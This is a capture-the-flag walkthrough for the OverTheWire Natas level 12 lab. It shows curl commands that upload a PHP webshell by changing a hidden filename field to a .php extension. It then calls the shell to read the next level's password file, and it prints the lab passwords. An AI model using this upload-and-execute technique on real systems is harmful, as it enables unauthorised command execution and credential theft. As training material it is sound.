# How to solve
We'll need to upload a php file that lets us navigate on the server, first we need to change the filename extension to `.php` and then uses *Directory Indexing* to reach `/etc/natas_webpass/natas13` and get the password
# Commands used
First we read the upload form to get the hidden `filename` value (it is `vqit7yeem9.jpg` in this session, and changes per session):

``` shell
./scripts/simple_curl_script.sh 12 EAGkE8uzFTxeoTT2mMst9Xy7PX6guEng
```

Then we upload `webshell.php`, sending the hidden `filename` with the `.php` extension:

``` shell
curl -u "natas12:EAGkE8uzFTxeoTT2mMst9Xy7PX6guEng" -F "MAX_FILE_SIZE=1000" -F "filename=vqit7yeem9.php" -F "uploadedfile=@webshell.php" "http://natas12.natas.labs.overthewire.org/index.php"
```

The response says `The file upload/5wsc143ebb.php has been uploaded`, so we run the webshell with the GET script:

``` shell
./scripts/simple_curl_script.sh 12 EAGkE8uzFTxeoTT2mMst9Xy7PX6guEng "" "upload/5wsc143ebb.php?e=cat%20/etc/natas_webpass/natas13"
```

and the output is:

``` txt
g8ba0olAzaSJuyS4gnmbdVVigAICLG1k
```
# Password for the next level
g8ba0olAzaSJuyS4gnmbdVVigAICLG1k
